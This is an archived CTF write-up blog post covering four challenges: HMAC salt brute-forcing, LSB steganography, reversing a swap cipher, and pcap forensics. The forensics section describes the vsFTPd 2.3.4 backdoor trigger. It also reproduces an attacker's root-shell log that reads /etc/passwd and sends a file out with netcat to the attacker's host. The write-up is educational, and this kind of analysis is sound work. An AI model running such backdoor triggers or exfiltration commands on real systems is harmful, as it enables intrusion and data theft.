---
title: New Year CTF 2026
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/NewYearCTF2026
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Solve CTF challenges including HMAC-SHA256 truncated MAC brute-force with salt recovery, LSB steganography extraction,
  reverse engineering of a swapping cipher,...
license: 版权归原作者所有
content_hash: sha256:e1aaa1e804c28d655488b35988062a86ba9eed8640d3a9dd9ba741c6a08f0a94
---

> **原文标题**：New Year CTF 2026
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/NewYearCTF2026>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Beginner

## babyCrypto

### Challenge

> We have many messages with short MAC-signatures. Recover the salt and find the flag.

dataset.json

json

```json
1{
2  "dataset": [
3    {
4      "message": "note_0:1d7b4557164378a4",
5      "mac": "ceaedcf7"
6    },
7    {
8      "message": "note_1:b1b33844da973317",
9      "mac": "9a97016b"
10    },
11    {
12      "message": "note_2:191eba3b56ed0839",
13      "mac": "6d590b3a"
14    },
15    {
16      "message": "note_3:9dce046ed38aca0e",
17      "mac": "308a46cc"
18    },
19    {
20      "message": "note_4:ee65ecd56ddc9552",
21      "mac": "82def9df"
22    },
23    {
24      "message": "note_5:7fe23fa92ff2e6ac",
25      "mac": "cee74da2"
26    },
27    {
28      "message": "note_6:b2bd5ce4f481f0eb",
29      "mac": "f3f7845a"
30    },
31    {
32      "message": "note_7:09532a0958de2d6a",
33      "mac": "2b8c44e4"
34    },
35    {
36      "message": "note_8:d43189805adbd249",
37      "mac": "2c573a8c"
38    },
39    {
40      "message": "note_9:9f79625391e648e3",
41      "mac": "a033fefa"
42    },
43    {
44      "message": "note_10:0380a9f5a3c8d435",
45      "mac": "02738a8c"
46    },
47    {
48      "message": "note_11:68942dd225be6735",
49      "mac": "7ba92bde"
50    },
51    {
52      "message": "note_12:4225bab8a94e98e9",
53      "mac": "0c835ad3"
54    },
55    {
56      "message": "note_13:89f6c2998057396a",
57      "mac": "7d871b89"
58    },
59    {
60      "message": "note_14:c70331941cdda465",
61      "mac": "210453dc"
62    },
63    {
64      "message": "note_15:cd6ed64b89bdb29a",
65      "mac": "74e82a4a"
66    },
67    {
68      "message": "note_16:0c7f14543baa22c5",
69      "mac": "05a85001"
70    },
71    {
72      "message": "note_17:ba9880eaa7d57c09",
73      "mac": "ca55ec66"
74    },
75    {
76      "message": "note_18:0ea7d5be4f64106b",
77      "mac": "41cb0f4c"
78    },
79    {
80      "message": "note_19:cc41d7110185aa49",
81      "mac": "3f9a3a75"
82    },
83    {
84      "message": "note_20:5d977fb8fc75d707",
85      "mac": "05510938"
86    },
87    {
88      "message": "note_21:9df10e67b2f00a25",
89      "mac": "cdbf4714"
90    },
91    {
92      "message": "note_22:8d18f45224b44af7",
93      "mac": "6c3a537d"
94    },
95    {
96      "message": "note_23:9bf61bf27204f949",
97      "mac": "3433ef45"
98    },
99    {
100      "message": "note_24:cfd8eefc41cf1fd2",
101      "mac": "037f7b4c"
102    },
103    {
104      "message": "note_25:05b162041e5cc7a9",
105      "mac": "d856529c"
106    },
107    {
108      "message": "note_26:b046a2c33344bb90",
109      "mac": "fba01062"
110    },
111    {
112      "message": "note_27:050bcaaf4ee6eda0",
113      "mac": "6cd7fad6"
114    },
115    {
116      "message": "note_28:55e289a889473d42",
117      "mac": "d5b42f87"
118    },
119    {
120      "message": "note_29:495ef10672ed6efa",
121      "mac": "1f052baf"
122    },
123    {
124      "message": "note_30:f5660ae8f933f9ce",
125      "mac": "d41e325d"
126    },
127    {
128      "message": "note_31:60d2b4c615dfbe4b",
129      "mac": "0c4335f0"
130    },
131    {
132      "message": "note_32:b3d19d55a06c5258",
133      "mac": "c3906c57"
134    },
135    {
136      "message": "note_33:6d2b63ad24b783c5",
137      "mac": "85397f0f"
138    },
139    {
140      "message": "note_34:9766204c3f1fcfd7",
141      "mac": "1ac91f03"
142    },
143    {
144      "message": "note_35:682f35ae79319f37",
145      "mac": "17b9b679"
146    },
147    {
148      "message": "note_36:63e4f5f01e298d44",
149      "mac": "6996c10e"
150    },
151    {
152      "message": "note_37:9e002726d4b21523",
153      "mac": "ee20a631"
154    },
155    {
156      "message": "note_38:26d1104e57375dfb",
157      "mac": "2ef357c7"
158    },
159    {
160      "message": "note_39:d0a0dd12c1f35da5",
161      "mac": "760e74fd"
162    },
163    {
164      "message": "note_40:88aa6d67519a1574",
165      "mac": "215b19f7"
166    },
167    {
168      "message": "note_41:cb2396ce6273f0a4",
169      "mac": "20cf3b30"
170    },
171    {
172      "message": "note_42:7024d4aead068595",
173      "mac": "a61248e9"
174    },
175    {
176      "message": "note_43:358638f04323ed6e",
177      "mac": "d219fe93"
178    },
179    {
180      "message": "note_44:9c9888eb842ef005",
181      "mac": "ba2e52a6"
182    },
183    {
184      "message": "note_45:f8ad132288aea161",
185      "mac": "a5af9fae"
186    },
187    {
188      "message": "note_46:6ba3290aa6064e6e",
189      "mac": "936991bf"
190    },
191    {
192      "message": "note_47:73a9adc4fa778cfb",
193      "mac": "7237a8ac"
194    },
195    {
196      "message": "note_48:ee99342974fdda0b",
197      "mac": "570db1d4"
198    },
199    {
200      "message": "note_49:443e25093dd0994e",
201      "mac": "7b5241bd"
202    },
203    {
204      "message": "note_50:781e62b034dcd73d",
205      "mac": "2a9e2afa"
206    },
207    {
208      "message": "note_51:9abbcba1b314d7a9",
209      "mac": "cb3e058e"
210    },
211    {
212      "message": "note_52:a9c4becad803f232",
213      "mac": "88d71216"
214    },
215    {
216      "message": "note_53:79c3546a0c1a8139",
217      "mac": "1dd998fe"
218    },
219    {
220      "message": "note_54:b797de4b4031e7a3",
221      "mac": "e8032553"
222    },
223    {
224      "message": "note_55:0c52733c0e4bc2cc",
225      "mac": "70afa56a"
226    },
227    {
228      "message": "note_56:b049a04d16696efe",
229      "mac": "6e529105"
230    },
231    {
232      "message": "note_57:2b67cd51a2b6ecaf",
233      "mac": "ff735925"
234    },
235    {
236      "message": "note_58:06d8d583e15c288d",
237      "mac": "ddecb772"
238    },
239    {
240      "message": "note_59:8485df1939931020",
241      "mac": "89b1f951"
242    },
243    {
244      "message": "note_60:0824108ebd0bdb76",
245      "mac": "94f1905e"
246    },
247    {
248      "message": "note_61:86beabcfb4f53f5d",
249      "mac": "b94ffff2"
250    },
251    {
252      "message": "note_62:05cca6d67b6046d0",
253      "mac": "f6127740"
254    },
255    {
256      "message": "note_63:c56a2be597052062",
257      "mac": "5002bbcd"
258    },
259    {
260      "message": "note_64:4da73912607b1504",
261      "mac": "3a24863e"
262    },
263    {
264      "message": "note_65:291ca654af8f623c",
265      "mac": "c712d5da"
266    },
267    {
268      "message": "note_66:01321a090a9ad9b0",
269      "mac": "932ae9c2"
270    },
271    {
272      "message": "note_67:c017caf79c36e403",
273      "mac": "39112d6d"
274    },
275    {
276      "message": "note_68:71dc47c1d8d24d03",
277      "mac": "f8e3f6a2"
278    },
279    {
280      "message": "note_69:a0aa67344d8c1fea",
281      "mac": "e9fae796"
282    },
283    {
284      "message": "note_70:b382459c0d00e569",
285      "mac": "e13ab170"
286    },
287    {
288      "message": "note_71:8977b352c75acbf4",
289      "mac": "b36861b8"
290    },
291    {
292      "message": "note_72:79fb02444ba34494",
293      "mac": "ced5ebe1"
294    },
295    {
296      "message": "note_73:18c810cf6fcbaf46",
297      "mac": "14cb6a40"
298    },
299    {
300      "message": "note_74:0a112da897650e5c",
301      "mac": "63245c02"
302    },
303    {
304      "message": "note_75:adb296eea83fe2a7",
305      "mac": "b0505750"
306    },
307    {
308      "message": "note_76:a7d2652c90198393",
309      "mac": "35f0ace2"
310    },
311    {
312      "message": "note_77:fd043e94cc108748",
313      "mac": "006230f9"
314    },
315    {
316      "message": "note_78:bdad95776fb67c56",
317      "mac": "c8cc3c20"
318    },
319    {
320      "message": "note_79:256d9f5ca3d25b16",
321      "mac": "f2c58c72"
322    },
323    {
324      "message": "note_80:b3bb32ef2927ae37",
325      "mac": "12457c91"
326    },
327    {
328      "message": "note_81:9676c3ec36227b71",
329      "mac": "39843690"
330    },
331    {
332      "message": "note_82:4bdb5ef3f0ac0f02",
333      "mac": "5f2a1130"
334    },
335    {
336      "message": "note_83:2285d23d9b3e1a38",
337      "mac": "b07c2be9"
338    },
339    {
340      "message": "note_84:2e6660b878c01dd5",
341      "mac": "a3fce998"
342    },
343    {
344      "message": "note_85:b5455651c496d4b0",
345      "mac": "8fe3d1a3"
346    },
347    {
348      "message": "note_86:35483bf25d56920c",
349      "mac": "5c1799d5"
350    },
351    {
352      "message": "note_87:93d2895cda2d9e9b",
353      "mac": "892628b3"
354    },
355    {
356      "message": "note_88:406ff2e6edf27e88",
357      "mac": "58bf6ca9"
358    },
359    {
360      "message": "note_89:e0c757c390d76555",
361      "mac": "1751a6ac"
362    },
363    {
364      "message": "note_90:101be3572b7eaab9",
365      "mac": "d1ad4c8e"
366    },
367    {
368      "message": "note_91:d7b82d62a3052caa",
369      "mac": "b88bc0da"
370    },
371    {
372      "message": "note_92:822f7d3ab54f340b",
373      "mac": "7c1665ca"
374    },
375    {
376      "message": "note_93:5740f0ff34b2658f",
377      "mac": "ac98d45c"
378    },
379    {
380      "message": "note_94:88f89a4395bbcd90",
381      "mac": "557ba555"
382    },
383    {
384      "message": "note_95:7b183f99fb8ab6e8",
385      "mac": "92aa945c"
386    },
387    {
388      "message": "note_96:c7d4637b4fb4b1b5",
389      "mac": "650090e6"
390    },
391    {
392      "message": "note_97:ae51c1eff161fb27",
393      "mac": "2b71a9ff"
394    },
395    {
396      "message": "note_98:b29cd82788ad7afe",
397      "mac": "1563a51a"
398    },
399    {
400      "message": "note_99:5d3364af29b110a1",
401      "mac": "3d7657e5"
402    },
403    {
404      "message": "note_100:c4d9e2927c790e24",
405      "mac": "7e533809"
406    },
407    {
408      "message": "note_101:d5d552d564a10d35",
409      "mac": "4bc69eec"
410    },
411    {
412      "message": "note_102:acaaf9c2c2051935",
413      "mac": "67aaffa7"
414    },
415    {
416      "message": "note_103:ef1e3d54462658e0",
417      "mac": "44110232"
418    },
419    {
420      "message": "note_104:aaa237516a654247",
421      "mac": "43e59553"
422    },
423    {
424      "message": "note_105:ea3d23a4e0f66175",
425      "mac": "fe7763b2"
426    },
427    {
428      "message": "note_106:16b23eab6971664b",
429      "mac": "bd35f0ed"
430    },
431    {
432      "message": "note_107:6b973c9ab6e39167",
433      "mac": "4d7c9a63"
434    },
435    {
436      "message": "note_108:0b17a76cf2d390fe",
437      "mac": "9f7e260c"
438    },
439    {
440      "message": "note_109:ac8a7cdaaddd31e7",
441      "mac": "b58f8298"
442    },
443    {
444      "message": "note_110:1f0762a4cf023a75",
445      "mac": "f21eff98"
446    },
447    {
448      "message": "note_111:91f167c298d14a00",
449      "mac": "1d09295c"
450    },
451    {
452      "message": "note_112:24e5b6146adf1097",
453      "mac": "27be4560"
454    },
455    {
456      "message": "note_113:8249c7cba0b2123a",
457      "mac": "b9243d25"
458    },
459    {
460      "message": "note_114:c932fdcaf5c1802d",
461      "mac": "5d1aeb27"
462    },
463    {
464      "message": "note_115:68608bb4d327de29",
465      "mac": "8064f355"
466    },
467    {
468      "message": "note_116:08d268cd38aba2e5",
469      "mac": "b8c8a48e"
470    },
471    {
472      "message": "note_117:51c91453c07b95bc",
473      "mac": "639f8985"
474    },
475    {
476      "message": "note_118:dfda0447c108cb42",
477      "mac": "bff82db9"
478    },
479    {
480      "message": "note_119:7475214f4a0c4551",
481      "mac": "f135d1d8"
482    },
483    {
484      "message": "note_120:9fde8f17c40425cc",
485      "mac": "777d9b50"
486    },
487    {
488      "message": "note_121:61e0f740e611c9f2",
489      "mac": "0d11ba73"
490    },
491    {
492      "message": "note_122:44de2de1e305984d",
493      "mac": "ac6a4628"
494    },
495    {
496      "message": "note_123:ad6cd06a79bdff25",
497      "mac": "0cb5c160"
498    },
499    {
500      "message": "note_124:73650022a43b2203",
501      "mac": "831c7b4a"
502    },
503    {
504      "message": "note_125:6e17cc21165e07c2",
505      "mac": "06fb10b5"
506    },
507    {
508      "message": "note_126:f987bbd4cede87b8",
509      "mac": "5e0d9b3b"
510    },
511    {
512      "message": "note_127:c77053d483fa3dfb",
513      "mac": "cc8ab886"
514    }
515  ],
516  "flag_enc": "641ca46700a47839aa6f1aae7131bb761a947a01be7131b86202bf5c0fbc621794540fa7770bb97e",
517  "params": {
518    "hmac": "HMAC-SHA256",
519    "trunc_bytes": 4,
520    "salt_len_bytes": 3,
521    "note": "salt is secret and same for all messages; flag_enc is XOR(flag, salt repeated)"
522  }
523}
```

### Solution

我们有：

- 128 条数据，每条是 `"note_i:xxxxxxxxxxxxxxxx"` 这样的消息（16 个十六进制字符，表示 8 字节数据），以及对应的 MAC 值（4 字节十六进制，即 `trunc_bytes: 4`）。
- 使用 `HMAC-SHA256`，只取输出前 4 字节作为 MAC。
- `salt_len_bytes = 3`，盐是 3 字节（24 位），对所有消息是相同的、秘密的。
- 最后有一个 `flag_enc`，是 flag 与 salt 重复异或得到的。

因此我们要先恢复 salt，然后解密 `flag_enc`。

已知：
MAC = `Truncate(HMAC-SHA256(salt, message), 4字节)`。

每个消息的 MAC 只有 4 字节（32 位），所以理论上如果我们可以枚举所有可能的 salt（3 字节 = 24 位），就可以检查它能否产生所有 128 条消息的对应 MAC，从而确定正确的 salt。

暴力枚举范围：(  ) 种可能，对每个 salt 计算 128 次 HMAC 并截断比较，计算量大约 ( ) 次 HMAC，在合理时间内可以用单机完成。

解题步骤：

1. 读取所有 `(message, mac)` 对。
2. 枚举所有可能的 3 字节 salt（0 到 0xFFFFFF）。
3. 对每个 salt，计算所有消息的 HMAC-SHA256，取前 4 字节与给定的 MAC 比较。
4. 如果所有 128 个 MAC 都匹配，该 salt 即为正确。
5. 用此 salt 作为重复密钥，与 `flag_enc` 异或得到 flag。

python

```python
1import hashlib
2import hmac
3import json
4
5# 给定数据
6data = {
7  "dataset": [
8    {"message": "note_0:1d7b4557164378a4", "mac": "ceaedcf7"},
9    # ...
10    {"message": "note_127:c77053d483fa3dfb", "mac": "cc8ab886"}
11  ],
12  "flag_enc": "641ca46700a47839aa6f1aae7131bb761a947a01be7131b86202bf5c0fbc621794540fa7770bb97e",
13  "params": {
14    "hmac": "HMAC-SHA256",
15    "trunc_bytes": 4,
16    "salt_len_bytes": 3,
17    "note": "salt is secret and same for all messages; flag_enc is XOR(flag, salt repeated)"
18  }
19}
20
21dataset = data['dataset']
22flag_enc_hex = data['flag_enc']
23
24# 先转换 mac 为 bytes 便于比较
25macs = []
26messages = []
27for entry in dataset:
28    messages.append(entry['message'].encode())
29    macs.append(bytes.fromhex(entry['mac']))
30
31flag_enc = bytes.fromhex(flag_enc_hex)
32
33# 暴力破解 salt
34def find_salt():
35    for salt_int in range(0x1000000):  # 0 ~ 0xFFFFFF
36        salt = salt_int.to_bytes(3, 'big')
37        ok = True
38        for msg, target_mac in zip(messages, macs):
39            h = hmac.new(salt, msg, hashlib.sha256).digest()
40            if h[:4] != target_mac:
41                ok = False
42                break
43        if ok:
44            return salt
45    return None
46
47salt = find_salt()
48print("Found salt:", salt.hex())
49
50# 解密 flag
51def xor_bytes(a, b):
52    return bytes(x ^ y for x, y in zip(a, b))
53
54# salt 重复到与 flag_enc 相同长度
55salt_repeated = (salt * (len(flag_enc) // 3 + 1))[:len(flag_enc)]
56flag = xor_bytes(flag_enc, salt_repeated)
57print(flag.decode('utf-8', errors='ignore'))
```

### FLAG

flag

```
🚩grodno{Walter_put_your_salt_away_Walter}
```

## babyStegano

### Challenge

> There are snowflakes on the window, but I think there is something behind them.

### Solution

LAB 隐写

text

```
1imagedata           .. text: "/34XYYCIK"
2b1,r,msb,xy         .. text: "\tr&xp2VD"
3b1,b,lsb,xy         .. text: "grodno{happy_new_year_ctfers}"
4b1,rgb,msb,xy       .. text: "&dT;qb'q\""
5b2,r,msb,xy         .. text: "T<\n%PI)4"
6b2,g,msb,xy         .. text: "W<\n%PI)4"
7b2,b,msb,xy         .. text: "\n\\\nj]JYU<\n%PI)4["
8b4,b,lsb,xy         .. text: "#5FfeUDDE"
```

### FLAG

flag

```
🚩grodno{happy_new_year_ctfers}
```

## babyReverse

### Challenge

> Let’s start with a warm-up:
> **ro1dnEoSeT{Sth_rgA_01r!G4trnvF#lm_L)#@#(m#}**

### Solution

c

```c
1// main
2int __fastcall main(int argc, const char **argv, const char **envp)
3{
4  int i; // [rsp+14h] [rbp-9Ch]
5  char dest[136]; // [rsp+20h] [rbp-90h] BYREF
6  unsigned __int64 v6; // [rsp+A8h] [rbp-8h]
7
8  v6 = __readfsqword(0x28u);
9  if ( argc > 1 )
10  {
11    if ( strlen(argv[1]) > 0x80 )
12    {
13      puts("String is too long");
14      return 1;
15    }
16    else
17    {
18      strncpy(dest, argv[1], 0x80u);
19      dest[128] = 0;
20      for ( i = 10; i > 1; --i )
21        swaper(dest, (unsigned int)i);
22      puts(dest);
23      return 0;
24    }
25  }
26  else
27  {
28    puts("Give me a string");
29    return 1;
30  }
31}
```

主函数的核心逻辑是循环调用 `swaper` 函数10次

c

```c
1// swaper
2__int64 __fastcall swaper(char *dest, int i)
3{
4  __int64 i_1; // rax
5  char v3; // [rsp+13h] [rbp-Dh]
6  int j; // [rsp+14h] [rbp-Ch]
7  size_t v5; // [rsp+18h] [rbp-8h]
8
9  v5 = strlen(dest);
10  for ( j = 0; ; j += i )
11  {
12    i_1 = i;
13    if ( j >= v5 - i )
14      break;
15    v3 = dest[j];
16    dest[j] = dest[j - 1 + i];
17    dest[j - 1 + i] = v3;
18  }
19  return i_1;
20}
```

`swaper` 函数的作用是交换

python

```python
1def swaper(dest, i):
2    dest = list(dest)
3    length = len(dest)
4    for j in range(0, length-i+1, i):
5        dest[j], dest[j+i-1] = dest[j+i-1], dest[j]
6    return ''.join(dest)
7
8def decode(encoded_str):
9    dest = encoded_str
10    for i in range(2, 11):
11        dest = swaper(dest, i)
12    return dest
13
14print(decode("ro1dnEoSeT{Sth_rgA_01r!G4trnvF#lm_L)#@#(m#}"))
```

### FLAG

flag

```
🚩grodno{StArT_Ever1th1nG_Fr0m_Sm4lL#!##@(#)}
```

# Forensics

## exFill

### Challenge

> Sniffers on the network can sometimes tell a lot

### Solution

攻击者（`192.168.56.102`）成功利用了目标机（`192.168.56.103`）上的 vsFTPd 2.3.4 后门漏洞 (CVE-2011-2523) 并获得了 Root Shell

- **ARP 扫描 (1-174包):** 攻击者通过 ARP 请求遍历扫描 `192.168.56.0/24` 网段，确认了目标 `.103` 的存在。
- **Nmap 诱饵扫描 (780包起):** 攻击者使用了 Nmap 的诱饵扫描（Decoy Scan），伪造了大量源 IP（如 `30.73.154.1` 等）来掩盖真实扫描行为。
- **服务版本识别 (1864包):** 攻击者识别出 21 端口运行的服务版本为 `vsFTPd 2.3.4`。
- **关键数据包 (3739包):** `Request: USER 3FVka:)` 触发 vsFTPd 2.3.4 后门的特征是在用户名后面加上 **`:)`**。
- **后门开启 (3750包起):**
  在发送完带 `:)` 的用户名后，目标主机的 **6200 端口** 会自动开启一个监听 Shell。
  流量显示攻击者立即发起了对 `192.168.56.103:6200` 的 TCP 连接：
  `42737 → 6200 [SYN] ... [SYN, ACK]`
- 交互过程 (3753包以后): 攻击者在 6200 端口进行了数据交换，这些是攻击者在 shell 中执行的命令及其回显。

![NewYearCTF2026-1](./images/01.webp)

shell

```shell
1id
2
3uid=0(root) gid=0(root)
4
5nohup  >/dev/null 2>&1
6echo edVwOOk1tE5Jlh2Z
7
8edVwOOk1tE5Jlh2Z
9
10echo GlJcbCAdmgnORA7Cq
11
12GlJcbCAdmgnORA7Cq
13
14
15id
16
17uid=0(root) gid=0(root)
18
19pwd
20
21/
22
23cat /etc/passwd
24
25root:x:0:0:root:/root:/bin/bash
26daemon:x:1:1:daemon:/usr/sbin:/bin/sh
27bin:x:2:2:bin:/bin:/bin/sh
28sys:x:3:3:sys:/dev:/bin/sh
29sync:x:4:65534:sync:/bin:/bin/sync
30games:x:5:60:games:/usr/games:/bin/sh
31man:x:6:12:man:/var/cache/man:/bin/sh
32lp:x:7:7:lp:/var/spool/lpd:/bin/sh
33mail:x:8:8:mail:/var/mail:/bin/sh
34news:x:9:9:news:/var/spool/news:/bin/sh
35uucp:x:10:10:uucp:/var/spool/uucp:/bin/sh
36proxy:x:13:13:proxy:/bin:/bin/sh
37www-data:x:33:33:www-data:/var/www:/bin/sh
38backup:x:34:34:backup:/var/backups:/bin/sh
39list:x:38:38:Mailing List Manager:/var/list:/bin/sh
40irc:x:39:39:ircd:/var/run/ircd:/bin/sh
41gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/bin/sh
42nobody:x:65534:65534:nobody:/nonexistent:/bin/sh
43libuuid:x:100:101::/var/lib/libuuid:/bin/sh
44dhcp:x:101:102::/nonexistent:/bin/false
45syslog:x:102:103::/home/syslog:/bin/false
46klog:x:103:104::/home/klog:/bin/false
47sshd:x:104:65534::/var/run/sshd:/usr/sbin/nologin
48msfadmin:x:1000:1000:msfadmin,,,:/home/msfadmin:/bin/bash
49bind:x:105:113::/var/cache/bind:/bin/false
50postfix:x:106:115::/var/spool/postfix:/bin/false
51ftp:x:107:65534::/home/ftp:/bin/false
52postgres:x:108:117:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash
53mysql:x:109:118:MySQL Server,,,:/var/lib/mysql:/bin/false
54tomcat55:x:110:65534::/usr/share/tomcat5.5:/bin/false
55distccd:x:111:65534::/:/bin/false
56user:x:1001:1001:just a user,111,,:/home/user:/bin/bash
57service:x:1002:1002:,,,:/home/service:/bin/bash
58telnetd:x:112:120::/nonexistent:/bin/false
59proftpd:x:113:65534::/var/run/proftpd:/bin/false
60statd:x:114:65534::/var/lib/nfs:/bin/false
61
62ls /home/msfadmin
63
64capture.pcap
65f1ag.jpg
66vulnerable
67
68cd /home/msfadmin
69ls -la
70
71total 520
72drwxr-xr-x 5 msfadmin msfadmin   4096 Jan  6 10:34 .
73drwxr-xr-x 6 root     root       4096 Apr 16  2010 ..
74lrwxrwxrwx 1 root     root          9 May 13  2012 .bash_history -> /dev/null
75drwxr-xr-x 4 msfadmin msfadmin   4096 Apr 17  2010 .distcc
76-rw------- 1 root     root       4174 May 14  2012 .mysql_history
77-rw------- 1 msfadmin msfadmin      9 Jan  6 09:45 .nano_history
78-rw-r--r-- 1 msfadmin msfadmin    586 Mar 16  2010 .profile
79-rwx------ 1 msfadmin msfadmin      4 May 20  2012 .rhosts
80drwx------ 2 msfadmin msfadmin   4096 May 17  2010 .ssh
81-rw-r--r-- 1 msfadmin msfadmin      0 May  7  2010 .sudo_as_admin_successful
82-rw-r--r-- 1 root     root     438272 Jan  6 10:39 capture.pcap
83-rw-r--r-- 1 msfadmin msfadmin  46852 Jan  6 09:45 f1ag.jpg
84drwxr-xr-x 6 msfadmin msfadmin   4096 Apr 27  2010 vulnerable
85
86sha256sum f1ag.jpg
87
88af811f3e2f6191bed1e625edc18e3ac37e1e165e0fdcbab4cfb9c301bbb5211f  f1ag.jpg
89
90base64 f1ag.jpg | nc 192.168.56.102 4444
91ls
92
93capture.pcap
94f1ag.jpg
95vulnerable
96
97base64 f1ag.jpg > tmp.file
98ls -l
99
100total 632
101-rw-r--r-- 1 root     root     520192 Jan  6 10:43 capture.pcap
102-rw-r--r-- 1 msfadmin msfadmin  46852 Jan  6 09:45 f1ag.jpg
103-rw------- 1 root     root      63294 Jan  6 10:43 tmp.file
104drwxr-xr-x 6 msfadmin msfadmin   4096 Apr 27  2010 vulnerable
105
106nc 192.168.56.102 < tmp.file
107
108no port[s] to connect to
109
110nc 192.168.56.102 4444 < tmp.file
111rm tmp.file
112echo 'U 4re hacked =D' > readme.txt
113exit
```

筛选 `tcp.port == 4444`，第一条结果追踪流

![NewYearCTF2026-2](./images/02.webp)

解码得到图片的文件尾存在隐写

![NewYearCTF2026-3](./images/03.webp)

### FLAG

flag

```
🚩grodno{it5_was_t00_s1mple_=D}
```
